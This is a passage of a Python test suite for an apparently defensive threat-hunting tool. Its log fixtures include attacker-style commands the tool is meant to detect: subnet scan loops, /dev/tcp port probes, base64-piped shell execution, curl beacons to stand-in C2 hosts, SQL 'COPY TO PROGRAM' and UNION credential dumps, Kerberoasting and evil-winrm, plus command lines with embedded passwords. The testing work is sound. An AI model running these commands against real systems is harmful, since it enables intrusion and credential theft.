            rpc_ioc = os.path.join(tmp, "rpc_ioc.csv")
            reqs = [
                {"id": 1, "method": "csv_columns"},
                {"id": 2, "method": "export_extract", "params": {"scope": "leadup", "format": "csv", "path": rpc_ext, "event_id": eid, "csv_columns": ["host", "event_text"]}},
                {"id": 3, "method": "export_iocs", "params": {"ioc_types": "fqdn", "path": rpc_ioc, "csv_columns": ["ioc_value", "ioc_type"]}},
            ]
            p_rpc = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                input="\n".join(json.dumps(r) for r in reqs) + "\n",
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_rpc.returncode, 0, p_rpc.stderr)
            resps = [json.loads(ln) for ln in p_rpc.stdout.splitlines() if ln.strip()]
            self.assertTrue(all(r["ok"] for r in resps), resps)
            self.assertIn("extract", resps[0]["result"])
            self.assertIn("ioc_unique", resps[0]["result"])
            with open(rpc_ext, encoding="utf-8", newline="") as fh:
                self.assertEqual(next(csv.reader(fh)), ["host", "event_text"])
            with open(rpc_ioc, encoding="utf-8", newline="") as fh:
                self.assertEqual(next(csv.reader(fh)), ["ioc_value", "ioc_type"])

            # CLI --list-csv-columns & --csv-columns
            p_list = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--list-csv-columns"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_list.returncode, 0, p_list.stderr)
            for sname in ("trace:", "extract:", "ioc:", "ioc_unique:"):
                self.assertIn(sname, p_list.stdout)

            cli_case = os.path.join(tmp, "cli_case.csv")
            p_cli_c = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "-o", cli_case, "--csv-columns", "rule_id,ts,hostname"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_cli_c.returncode, 0, p_cli_c.stderr)
            with open(cli_case, encoding="utf-8", newline="") as fh:
                self.assertEqual(next(csv.reader(fh)), ["rule_id", "ts", "hostname"])

            cli_ioc = os.path.join(tmp, "cli_ioc.csv")
            p_cli_i = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", log_p, "--extract", "fqdn", "--extract-out", cli_ioc, "--csv-columns", "ioc_value,ts", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_cli_i.returncode, 0, p_cli_i.stderr)
            with open(cli_ioc, encoding="utf-8", newline="") as fh:
                self.assertEqual(next(csv.reader(fh)), ["ioc_value", "ts"])

    def test_connections_enum_loops_and_rpc(self) -> None:
        import base64

        b64_loop = base64.b64encode(
            b"for i in $(seq 1 10); do ping -c 1 8.8.8.$i; done"
        ).decode()
        log_lines = [
            "2026-12-16 09:00:00 for i in $(seq 1 254); do ping -c 1 -W 1 10.0.1.$i; done",
            "2026-12-16 09:01:00 for p in 22 80 443 445; do timeout 1 bash -c \"echo >/dev/tcp/10.0.2.5/$p\"; done",
            "2026-12-16 09:02:00 for ip in 10.0.3.{1..20}; do nc -zv $ip 22; done",
            "2026-12-16 09:03:00 while read h; do ssh -o BatchMode=yes admin@$h id; done < targets.txt",
            "2026-12-16 09:04:00 1..50 | % { Test-NetConnection -ComputerName \"172.16.0.$_\" -Port 445 }",
            "2026-12-16 09:05:00 python3 -c \"import socket; [socket.create_connection(('10.9.9.9', p)) for p in range(1, 30)]\"",
            f"2026-12-16 09:06:00 echo {b64_loop} | base64 -d | bash",
            "2026-12-16 09:07:00 ssh svc@db01.corp.local -p 2222",
            "2026-12-16 09:08:00 curl https://c2.invalid/beacon",
            "2026-12-16 09:09:00 whoami && sudo -l",
            "2026-12-16 09:10:00 ldapsearch -x -H ldap://dc01.corp.local -b dc=corp,dc=local",
            "2026-12-16 09:11:00 systemctl status falcon-sensor",
            "2026-12-16 09:12:00 ping -c 1 1.1.1.9",
        ]

        with tempfile.TemporaryDirectory(prefix="mh_net_enum_") as tmp:
            db_p = os.path.join(tmp, "net.db")
            log_p = os.path.join(tmp, "net.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("\n".join(log_lines) + "\n")

            env = dict(os.environ)
            env["PYTHONPATH"] = _SRC_DIR
            p_ing = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", log_p, "--db", db_p, "--host", "web01", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_ing.returncode, 0, p_ing.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                res = db.get_connections_and_enum()
                s = res["summary"]
                self.assertGreaterEqual(s["total_loops"], 7, res["items"])
                self.assertGreaterEqual(s["total_connections"], 3)
                self.assertGreaterEqual(s["total_enum"], 4)
                self.assertGreaterEqual(s["internal_targets"], 3)
                self.assertGreaterEqual(s["internet_targets"], 2)

                tgts = {t["target"]: t for t in res["targets"]}
                self.assertIn("10.0.1.1-254", tgts)
                self.assertTrue(tgts["10.0.1.1-254"]["via_loop"])
                self.assertEqual(tgts["10.0.1.1-254"]["ip_scope"], "internal")

                self.assertIn("10.0.2.5", tgts)
                self.assertIn("22", tgts["10.0.2.5"]["ports"])
                self.assertIn("445", tgts["10.0.2.5"]["ports"])

                self.assertIn("10.0.3.1-20", tgts)
                self.assertIn("<file:targets.txt>", tgts)
                self.assertEqual(tgts["<file:targets.txt>"]["ip_scope"], "file")

                self.assertIn("172.16.0.1-50", tgts)
                self.assertIn("10.9.9.9", tgts)
                self.assertIn("1-29", tgts["10.9.9.9"]["ports"])

                self.assertIn("8.8.8.1-10", tgts)
                self.assertEqual(tgts["8.8.8.1-10"]["ip_scope"], "internet")
                self.assertTrue(any(it["from_decoded"] and it["is_loop"] for it in res["items"]))

                self.assertIn("db01.corp.local", tgts)
                self.assertIn("2222", tgts["db01.corp.local"]["ports"])
                self.assertIn("c2.invalid", tgts)

                cat_keys = {c["key"] for c in res["categories"]}
                for expected in ("loop", "connection", "user_priv_enum", "ad_domain_enum", "defense_enum"):
                    self.assertIn(expected, cat_keys, cat_keys)

                # Noise exclusion, host filter, and verified-only filter
                evs = db.list_events()["events"]
                noisy_ev = next(e for e in evs if "1.1.1.9" in e["text"])
                db.set_events_triage([noisy_ev["id"]], "noise")
                res_no_noise = db.get_connections_and_enum()
                self.assertNotIn("1.1.1.9", {t["target"] for t in res_no_noise["targets"]})
                res_with_noise = db.get_connections_and_enum(include_noise=True)
                self.assertIn("1.1.1.9", {t["target"] for t in res_with_noise["targets"]})

                ver_ev = next(e for e in evs if "c2.invalid" in e["text"])
                db.set_events_verified([ver_ev["id"]], True)
                res_ver = db.get_connections_and_enum(verified_only=True)
                self.assertEqual({t["target"] for t in res_ver["targets"]}, {"c2.invalid"})

                res_other_host = db.get_connections_and_enum(hosts=["nonexistent"])
                self.assertEqual(res_other_host["summary"]["total_items"], 0)

            # RPC roundtrip
            reqs = [{"id": 1, "method": "connections_enum"}]
            p_rpc = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                input="\n".join(json.dumps(r) for r in reqs) + "\n",
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_rpc.returncode, 0, p_rpc.stderr)
            resps = [json.loads(ln) for ln in p_rpc.stdout.splitlines() if ln.strip()]
            self.assertTrue(resps and resps[0]["ok"], resps)
            self.assertGreaterEqual(resps[0]["result"]["summary"]["total_loops"], 7)

    def test_bulk_update_and_delete_events_db_and_rpc(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_bulk_") as tmp:
            db_p = os.path.join(tmp, "bulk.db")
            log_p = os.path.join(tmp, "bulk.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("2026-12-16 10:00:00 curl https://one.invalid/a\n")
                fh.write("2026-12-16 10:01:00 curl https://two.invalid/b\n")
                fh.write("2026-12-16 10:02:00 curl https://three.invalid/c\n")

            env = dict(os.environ)
            env["PYTHONPATH"] = _SRC_DIR
            p_ing = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", log_p, "--db", db_p, "--host", "web01", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_ing.returncode, 0, p_ing.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                evs = db.list_events()["events"]
                self.assertEqual(len(evs), 3)
                e1, e2, e3 = evs[0]["id"], evs[1]["id"], evs[2]["id"]

                # Bulk update e1 and e2; e3 stays untouched
                res_u = db.update_events_bulk(
                    [e1, e2],
                    triage_status="confirmed",
                    severity_override="critical",
                    mitre_override="T1518.001",
                    notes="bulk triaged",
                )
                self.assertEqual(res_u["updated"], 2)
                d1 = db.get_event_detail(e1)["event"]
                d2 = db.get_event_detail(e2)["event"]
                d3 = db.get_event_detail(e3)["event"]
                for d in (d1, d2):
                    self.assertEqual(d["triage_status"], "confirmed")
                    self.assertEqual(d["severity_override"], "critical")
                    self.assertEqual(d["mitre_override"], "T1518.001")
                    self.assertTrue(d["verified"])
                    self.assertEqual(d["notes"], "bulk triaged")
                self.assertEqual(d3["triage_status"], "active")
                self.assertEqual(d3["notes"], "")
                self.assertFalse(d3["verified"])

                # Selective partial update leaves other columns alone
                db.update_events_bulk([e1, e2], mitre_override="")
                self.assertEqual(db.get_event_detail(e1)["event"]["mitre_override"], "")
                self.assertEqual(db.get_event_detail(e1)["event"]["notes"], "bulk triaged")
                self.assertFalse(db.get_event_detail(e1)["event"]["verified"])

            # RPC update_events_bulk + delete_events
            reqs = [
                {"id": 1, "method": "update_events_bulk", "params": {"event_ids": [e1, e2], "triage_status": "noise"}},
                {"id": 2, "method": "delete_events", "params": {"event_ids": [e1, e2]}},
                {"id": 3, "method": "list_events", "params": {"include_noise": True}},
            ]
            p_rpc = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                input="\n".join(json.dumps(r) for r in reqs) + "\n",
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_rpc.returncode, 0, p_rpc.stderr)
            resps = [json.loads(ln) for ln in p_rpc.stdout.splitlines() if ln.strip()]
            self.assertTrue(all(r["ok"] for r in resps), resps)
            self.assertEqual(resps[0]["result"]["updated"], 2)
            self.assertEqual(resps[1]["result"]["deleted"], 2)
            self.assertEqual(resps[2]["result"]["total"], 1)
            self.assertEqual(resps[2]["result"]["events"][0]["id"], e3)

    def test_user_extraction_migration_and_extract_outputs(self) -> None:
        from motlhala import trace_hunt

        # Positive extraction cases
        self.assertEqual(
            trace_hunt.extract_user_from_text("2026-12-16 09:00:00 sudo: alice : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/id"),
            "alice",
        )
        self.assertEqual(
            trace_hunt.extract_user_from_text("Dec 16 09:01:00 web01 sshd[123]: Accepted publickey for bob from 10.0.0.2 port 55222"),
            "bob",
        )
        self.assertEqual(
            trace_hunt.extract_user_from_text("EventID=4624 | AccountName=CORP\\jdoe | IpAddress=10.0.0.5"),
            "CORP\\jdoe",
        )
        self.assertEqual(
            trace_hunt.extract_user_from_text("InitiatingProcessAccountName=svc_backup | ProcessCommandLine=whoami"),
            "svc_backup",
        )
        self.assertEqual(
            trace_hunt.extract_user_from_text("uid=0(root) gid=0(root) groups=0(root)"),
            "root",
        )
        self.assertEqual(
            trace_hunt.extract_user_from_text("ssh admin@10.0.0.5 id"),
            "admin",
        )
        self.assertEqual(
            trace_hunt.extract_user_from_text('AccountName=NT AUTHORITY\\SYSTEM | Process=cmd.exe'),
            "NT AUTHORITY\\SYSTEM",
        )

        # Negative cases (must not false-positive)
        self.assertEqual(trace_hunt.extract_user_from_text("User-Agent: curl/7.81.0"), "")
        self.assertEqual(trace_hunt.extract_user_from_text("C:\\Windows\\System32\\cmd.exe"), "")
        self.assertEqual(trace_hunt.extract_user_from_text("password=secret"), "")
        self.assertEqual(trace_hunt.extract_user_from_text("user=unknown"), "")

        with tempfile.TemporaryDirectory(prefix="mh_user_") as tmp:
            # 1. Explicit --user-col CSV ingestion
            csv_custom = os.path.join(tmp, "custom.csv")
            with open(csv_custom, "w", encoding="utf-8", newline="") as fh:
                w = csv.writer(fh)
                w.writerow(["EventTime", "DeviceName", "OperatorAcct", "Command"])
                w.writerow(["2026-12-16 10:00:00", "web01", "CORP\\alice", "curl https://evil.example/a"])
                w.writerow(["2026-12-16 10:01:00", "web01", "bob", "ssh db01.corp.local"])

            db_p = os.path.join(tmp, "user_case.db")
            env = dict(os.environ)
            env["PYTHONPATH"] = _SRC_DIR
            p_ing = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace", csv_custom,
                    "--db", db_p,
                    "--ts-col", "EventTime",
                    "--host-col", "DeviceName",
                    "--user-col", "OperatorAcct",
                    "--event-col", "Command",
                    "--no-progress",
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_ing.returncode, 0, p_ing.stderr)

            # 2. Auto-detected CSV AccountName column ingestion
            csv_auto = os.path.join(tmp, "auto.csv")
            with open(csv_auto, "w", encoding="utf-8", newline="") as fh:
                w = csv.writer(fh)
                w.writerow(["Timestamp", "Host", "AccountName", "Command"])
                w.writerow(["2026-12-16 10:02:00", "db01", "svc_sql", "curl https://evil.example/b"])
            p_auto = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace", csv_auto,
                    "--db", db_p, "--event-col", "Command", "--no-progress",
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_auto.returncode, 0, p_auto.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                evs = db.list_events()["events"]
                self.assertEqual(len(evs), 3)
                by_text = {e["text"]: e for e in evs}
                self.assertEqual(by_text["curl https://evil.example/a"]["user"], "CORP\\alice")
                self.assertEqual(by_text["ssh db01.corp.local"]["user"], "bob")
                self.assertEqual(by_text["curl https://evil.example/b"]["user"], "svc_sql")

                # Search matches user column too
                srch = db.list_events(query="svc_sql")["events"]
                self.assertEqual(len(srch), 1)
                self.assertEqual(srch[0]["user"], "svc_sql")

                e1, e2 = evs[0]["id"], evs[1]["id"]
                self.assertEqual(db.get_event_detail(e1)["event"]["user"], "CORP\\alice")
                db.add_trace_step("TRACE-001", stage="execute", summary="alice curl", event_id=e1, title="Alice Trace")

                # Leadup & pinned & case exports across CSV, Typst, MD, JSON (+ PDF if typst exists)
                for scope, kw in (
                    ("leadup", {"event_id": e2}),
                    ("pinned", {"event_ids": [e1, e2]}),
                    ("case", {}),
                ):
                    out_csv = os.path.join(tmp, f"{scope}.csv")
                    db.export_extract(scope=scope, fmt="csv", out_path=out_csv, **kw)
                    with open(out_csv, "r", encoding="utf-8") as fh:
                        rows = list(csv.DictReader(fh))
                    self.assertIn("user", rows[0], f"missing user col in {scope}.csv")
                    self.assertTrue(any(r["user"] == "CORP\\alice" for r in rows), f"{scope}.csv: {rows}")

                    out_typ = os.path.join(tmp, f"{scope}.typ")
                    db.export_extract(scope=scope, fmt="typst", out_path=out_typ, **kw)
                    with open(out_typ, "r", encoding="utf-8") as fh:
                        typ_txt = fh.read()
                    if scope != "case":
                        self.assertIn('strong("User")', typ_txt)
                        self.assertIn('"Users"', typ_txt)
                    self.assertIn("alice", typ_txt)

                    out_md = os.path.join(tmp, f"{scope}.md")
                    db.export_extract(scope=scope, fmt="md", out_path=out_md, **kw)
                    with open(out_md, "r", encoding="utf-8") as fh:
                        md_txt = fh.read()
                    self.assertIn("| User |", md_txt)
                    self.assertIn("alice", md_txt)

                    out_json = os.path.join(tmp, f"{scope}.json")
                    db.export_extract(scope=scope, fmt="json", out_path=out_json, **kw)
                    with open(out_json, "r", encoding="utf-8") as fh:
                        jd = json.load(fh)
                    items = jd["findings"] if scope == "case" else jd["steps"]
                    self.assertTrue(any(it.get("user") == "CORP\\alice" for it in items), items)

                # Markdown card-only mode
                out_md_cards = os.path.join(tmp, "pinned_cards.md")
                db.export_extract(
                    scope="pinned", fmt="md", out_path=out_md_cards,
                    event_ids=[e1], include_cards=True, include_table=False,
                )
                with open(out_md_cards, "r", encoding="utf-8") as fh:
                    self.assertIn("**User**: `CORP\\alice`", fh.read())

                # Custom CSV column order with user
                out_custom_csv = os.path.join(tmp, "custom_cols.csv")
                db.export_extract(
                    scope="pinned", fmt="csv", out_path=out_custom_csv,
                    event_ids=[e1], csv_columns="ts,host,user,event_text",
                )
                with open(out_custom_csv, "r", encoding="utf-8") as fh:
                    hdr = next(csv.reader(fh))
                self.assertEqual(hdr, ["ts", "host", "user", "event_text"])

                # IOC CSV (occurrences & unique rollup)
                out_ioc = os.path.join(tmp, "iocs.csv")
                db.export_iocs_csv(["fqdn"], out_path=out_ioc, unique=False)
                with open(out_ioc, "r", encoding="utf-8") as fh:
                    ioc_rows = list(csv.DictReader(fh))
                self.assertIn("user", ioc_rows[0])
                self.assertTrue(any(r["user"] == "CORP\\alice" for r in ioc_rows))

                out_ioc_u = os.path.join(tmp, "iocs_unique.csv")
                db.export_iocs_csv(["fqdn"], out_path=out_ioc_u, unique=True)
                with open(out_ioc_u, "r", encoding="utf-8") as fh:
                    ioc_u_rows = list(csv.DictReader(fh))
                self.assertIn("users", ioc_u_rows[0])
                self.assertTrue(any("CORP\\alice" in r["users"] for r in ioc_u_rows))

                # Direct PDF compile when typst is installed
                import shutil

                if shutil.which("typst"):
                    out_pdf = os.path.join(tmp, "pinned.pdf")
                    db.export_extract(scope="pinned", fmt="pdf", out_path=out_pdf, event_ids=[e1, e2])
                    self.assertTrue(os.path.isfile(out_pdf))
                    with open(out_pdf, "rb") as fh:
                        self.assertTrue(fh.read(5) == b"%PDF-")

            # 3. Backwards-compatible migration for legacy DB missing events.user + on-the-fly inference
            import sqlite3

            old_db = os.path.join(tmp, "legacy.db")
            conn = sqlite3.connect(old_db)
            conn.execute(
                """
                CREATE TABLE events (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    fingerprint TEXT NOT NULL UNIQUE,
                    ts TEXT NOT NULL DEFAULT '',
                    ts_epoch REAL,
                    host TEXT NOT NULL DEFAULT '',
                    source TEXT NOT NULL DEFAULT '',
                    file TEXT NOT NULL DEFAULT '',
                    line_no INTEGER NOT NULL DEFAULT 0,
                    text TEXT NOT NULL,
                    decoded_text TEXT NOT NULL DEFAULT '',
                    manual INTEGER NOT NULL DEFAULT 0,
                    notes TEXT NOT NULL DEFAULT ''
                )
                """
            )
            conn.execute(
                "INSERT INTO events (fingerprint, ts, ts_epoch, host, source, file, line_no, text) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                ("fp1", "2026-12-16 11:00:00", 1765882800.0, "app01", "syslog", "auth.log", 1, "sudo: charlie : TTY=pts/0 ; USER=root ; COMMAND=/bin/sh"),
            )
            conn.commit()
            conn.close()

            with trace_db.TraceGraphDB(old_db) as db_old:
                cols = {r[1] for r in db_old.conn.execute("PRAGMA table_info(events)").fetchall()}
                self.assertIn("user", cols)
                evs_old = db_old.list_events()["events"]
                self.assertEqual(len(evs_old), 1)
                self.assertEqual(evs_old[0]["user"], "charlie")
                out_old_csv = os.path.join(tmp, "legacy_extract.csv")
                db_old.export_extract(scope="pinned", fmt="csv", out_path=out_old_csv, event_ids=[evs_old[0]["id"]])
                with open(out_old_csv, "r", encoding="utf-8") as fh:
                    old_rows = list(csv.DictReader(fh))
                self.assertEqual(old_rows[0]["user"], "charlie")

    def test_db_queries_concatenation_interpreters_sql_and_rpc(self) -> None:
        import base64

        b64_pg = base64.b64encode(b"COPY users TO PROGRAM 'id'").decode("ascii")
        # CHAR(83,69,76,69,67,84,32,42,32,70,82,79,77,32,115,101,99,114,101,116,115) = "SELECT * FROM secrets"
        char_sql = "CHAR(83,69,76,69,67,84,32,42,32,70,82,79,77,32,115,101,99,114,101,116,115)"
        log_lines = [
            # Intra-event string concatenation
            "2026-12-16 12:00:00 python3 -c 'cur.execute(\"SEL\" + \"ECT * \" + \"FROM users\")'",
            "2026-12-16 12:01:00 php -r 'mysqli_query($c, \"SEL\" . \"ECT id FROM accounts\");'",
            "2026-12-16 12:02:00 psql -c \"SELECT 'ad' || 'min' FROM pg_shadow\"",
            "2026-12-16 12:03:00 mysql -e \"CONCAT('SEL', 'ECT * FROM ', 'customers')\"",
            f"2026-12-16 12:04:00 sqlcmd -Q {char_sql}",
            "2026-12-16 12:05:00 Invoke-Sqlcmd -Query \"S`EL`EC`T * FROM sys.databases\"",
            # Multi-event shell variable concatenation
            "2026-12-16 12:06:00 q=\"SELECT username, hash \"",
            "2026-12-16 12:06:02 q+=\"FROM admin_users \"",
            "2026-12-16 12:06:05 psql -h 10.0.0.5 -U postgres -d prod -c \"$q\"",
            # Multi-event staged .sql file
            "2026-12-16 12:07:00 echo \"SELECT * \" > /tmp/dump.sql",
            "2026-12-16 12:07:02 echo \"FROM secrets;\" >> /tmp/dump.sql",
            "2026-12-16 12:07:04 mysql -u root < /tmp/dump.sql",
            # Base64-decoded SQL RCE
            f"2026-12-16 12:08:00 echo {b64_pg} | base64 -d | psql",
            # Raw SQL syntax without interpreter
            "2026-12-16 12:09:00 UNION SELECT username, password FROM credentials",
            # Noise / false-positive guards (MUST NOT be flagged)
            "2026-12-16 12:10:00 please select the config file from disk",
            "2026-12-16 12:11:00 delete from cache",
            "2026-12-16 12:12:00 update settings set to true",
        ]

        with tempfile.TemporaryDirectory(prefix="mh_dbq_") as tmp:
            db_p = os.path.join(tmp, "dbq.db")
            log_p = os.path.join(tmp, "dbq.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("\n".join(log_lines) + "\n")

            env = dict(os.environ)
            env["PYTHONPATH"] = _SRC_DIR
            p_ing = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", log_p, "--db", db_p, "--host", "web01", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_ing.returncode, 0, p_ing.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                res = db.get_db_queries()
                s = res["summary"]
                items = res["items"]
                self.assertGreaterEqual(s["total_queries"], 10, items)
                self.assertGreaterEqual(s["total_concat"], 7, items)
                self.assertGreaterEqual(s["total_rce"], 1, items)

                # Verify false-positive guards excluded English prose
                all_recon = " | ".join(it["reconstructed_query"].lower() for it in items)
                self.assertNotIn("config file from disk", all_recon)
                self.assertNotIn("delete from cache", all_recon)
                self.assertNotIn("update settings set to true", all_recon)

                # Verify multi-event variable stitching
                mv = next((it for it in items if it["concat_method"] == "multi_event_var"), None)
                self.assertIsNotNone(mv, items)
                self.assertTrue(mv["is_concatenated"])
                self.assertEqual(mv["fragment_count"], 3)
                self.assertIn("admin_users", mv["tables"])
                self.assertEqual(mv["db_host"], "10.0.0.5")
                self.assertEqual(mv["db_name"], "prod")
                self.assertEqual(mv["db_user"], "postgres")

                # Verify staged .sql file stitching
                sf = next((it for it in items if it["concat_method"] == "sql_file_staged"), None)
                self.assertIsNotNone(sf, items)
                self.assertIn("secrets", sf["tables"])
                self.assertEqual(sf["engine"], "mysql")

                # Verify Base64-decoded COPY ... TO PROGRAM
                b64_it = next((it for it in items if it["from_decoded"]), None)
                self.assertIsNotNone(b64_it, items)
                self.assertEqual(b64_it["category"], "rce_os")
                self.assertEqual(b64_it["severity"], "critical")

                # Verify raw SQL syntax without interpreter
                raw_it = next((it for it in items if "credentials" in it["tables"]), None)
                self.assertIsNotNone(raw_it, items)
                self.assertEqual(raw_it["detect_via"], "sql_syntax")

                # Verify CHAR(...) decode
                chr_it = next((it for it in items if it["concat_method"] == "char_hex_decode"), None)
                self.assertIsNotNone(chr_it, items)
                self.assertIn("SELECT * FROM secrets", chr_it["reconstructed_query"])

                # Verify PowerShell backtick de-obfuscation
                ps_it = next((it for it in items if it["concat_method"] == "ps_backtick"), None)
                self.assertIsNotNone(ps_it, items)
                self.assertIn("sys.databases", ps_it["tables"])

                # Verify noise exclusion, host filter, and verified_only filter
                db.set_events_triage([raw_it["event_id"]], "noise")
                res_nn = db.get_db_queries()
                self.assertFalse(any("credentials" in it["tables"] for it in res_nn["items"]))
                res_wn = db.get_db_queries(include_noise=True)
                self.assertTrue(any("credentials" in it["tables"] for it in res_wn["items"]))

                db.set_events_verified([b64_it["event_id"]], True)
                res_ver = db.get_db_queries(verified_only=True)
                self.assertEqual(len(res_ver["items"]), 1)
                self.assertEqual(res_ver["items"][0]["category"], "rce_os")

                self.assertEqual(db.get_db_queries(hosts=["otherhost"])["summary"]["total_queries"], 0)

            # Verify JSON-lines RPC roundtrip
            p_rpc = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                input=json.dumps({"id": 1, "method": "db_queries"}) + "\n",
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_rpc.returncode, 0, p_rpc.stderr)
            resps = [json.loads(ln) for ln in p_rpc.stdout.splitlines() if ln.strip()]
            self.assertTrue(resps and resps[0]["ok"], resps)
            self.assertGreaterEqual(resps[0]["result"]["summary"]["total_concat"], 7)

    def test_db_targets_creds_and_conn_enum_protocols_linux_kerberos(self) -> None:
        env = dict(os.environ)
        env["PYTHONPATH"] = _SRC_DIR

        with tempfile.TemporaryDirectory(prefix="mh_dbcred_proto_") as tmp:
            # --- Part A: DB target host, port, user & credentials (dialect-aware) ---
            db_p = os.path.join(tmp, "creds.db")
            log_p = os.path.join(tmp, "creds.log")
            db_lines = [
                '2026-12-16 13:00:00 PGPASSWORD=s3cr3t psql -h 10.0.0.5 -p 5432 -U postgres -d prod -c "SELECT * FROM users"',
                '2026-12-16 13:01:00 mysql -h db02.corp.local -P 3306 -u root -pMySqlPass99 -e "SELECT * FROM users"',
                "2026-12-16 13:02:00 sqlcmd -S 10.0.0.9,1433 -U sa -P 'Admin!123' -Q \"SELECT @@version\"",
                "2026-12-16 13:03:00 mssqlclient.py CORP/sa:P@ss123@10.0.0.9",
            ]
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("\n".join(db_lines) + "\n")
            p1 = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", log_p, "--db", db_p, "--host", "ops01", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p1.returncode, 0, p1.stderr)
            with trace_db.TraceGraphDB(db_p) as db:
                res = db.get_db_queries()
                s = res["summary"]
                items = res["items"]
                self.assertGreaterEqual(s["total_with_creds"], 4, items)
                self.assertGreaterEqual(s["unique_db_hosts"], 3, res["targets"])

                pg = next(it for it in items if it["interpreter"] == "psql")
                self.assertEqual(pg["db_host"], "10.0.0.5")
                self.assertEqual(pg["db_port"], "5432")
                self.assertEqual(pg["db_user"], "postgres")
                self.assertTrue(any("PGPASSWORD=s3cr3t" in c for c in pg["db_creds"]), pg["db_creds"])

                my = next(it for it in items if it["interpreter"] == "mysql")
                self.assertEqual(my["db_host"], "db02.corp.local")
                self.assertEqual(my["db_port"], "3306")
                self.assertEqual(my["db_user"], "root")
                self.assertTrue(any("-pMySqlPass99" in c for c in my["db_creds"]), my["db_creds"])

                ms = next(it for it in items if it["interpreter"] == "sqlcmd")
                self.assertEqual(ms["db_host"], "10.0.0.9")
                self.assertEqual(ms["db_port"], "1433")
                self.assertEqual(ms["db_user"], "sa")
                self.assertTrue(any("Admin!123" in c for c in ms["db_creds"]), ms["db_creds"])

                imp = next(it for it in items if it["interpreter"] == "mssqlclient.py")
                self.assertEqual(imp["db_host"], "10.0.0.9")
                self.assertEqual(imp["db_user"], "CORP/sa")
                self.assertTrue(any("P@ss123" in c for c in imp["db_creds"]), imp["db_creds"])

                host_tgts = {t["target"]: t for t in res["targets"] if t["kind"] == "db_host"}
                self.assertIn("10.0.0.5:5432", host_tgts)
                self.assertIn("db02.corp.local:3306", host_tgts)
                self.assertIn("postgres", host_tgts["10.0.0.5:5432"]["db_users"])
                self.assertTrue(host_tgts["10.0.0.5:5432"]["creds"])

            # --- Part B: Conn & Enum protocol sections + Linux Kerberos/AD alerting ---
            proto_db = os.path.join(tmp, "proto.db")
            linux_log = os.path.join(tmp, "linux_auth.log")
            win_log = os.path.join(tmp, "win_cmd.log")
            with open(linux_log, "w", encoding="utf-8") as fh:
                fh.write("\n".join([
                    "2026-12-16 14:00:00 ssh svc@10.0.0.30 id",
                    "2026-12-16 14:01:00 sudo kinit administrator@CORP.LOCAL",
                    "2026-12-16 14:01:30 export KRB5CCNAME=/tmp/admin.ccache",
                    "2026-12-16 14:02:00 impacket-GetUserSPNs CORP/svc:Pass123 -dc-ip 10.0.0.10 -request",
                    "2026-12-16 14:03:00 evil-winrm -i 10.0.0.20 -u admin",
                    "2026-12-16 14:04:00 smbclient //10.0.0.20/C$ -U admin",
                    "2026-12-16 14:05:00 ldapsearch -x -H ldap://10.0.0.10 -b dc=corp,dc=local",
                    "2026-12-16 14:06:00 xfreerdp /v:10.0.0.25 /u:admin",
                    "2026-12-16 14:07:00 curl https://c2.invalid/stage",
                ]) + "\n")
            with open(win_log, "w", encoding="utf-8") as fh:
                fh.write("2026-12-16 14:10:00 C:\\Windows\\System32\\cmd.exe /c klist\n")

            p2 = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", linux_log, "--db", proto_db, "--host", "lnx01", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p2.returncode, 0, p2.stderr)
            p3 = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", win_log, "--db", proto_db, "--host", "wkst01", "--no-progress"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p3.returncode, 0, p3.stderr)

            with trace_db.TraceGraphDB(proto_db) as db:
                ne = db.get_connections_and_enum()
                cat_keys = {c["key"] for c in ne["categories"]}
                for expected in ("proto_ssh", "proto_winrm", "proto_ldap", "proto_kerberos", "proto_smb", "proto_rdp", "proto_http_net"):
                    self.assertIn(expected, cat_keys, cat_keys)
                self.assertGreaterEqual(ne["summary"]["linux_kerberos"], 2, ne["summary"])
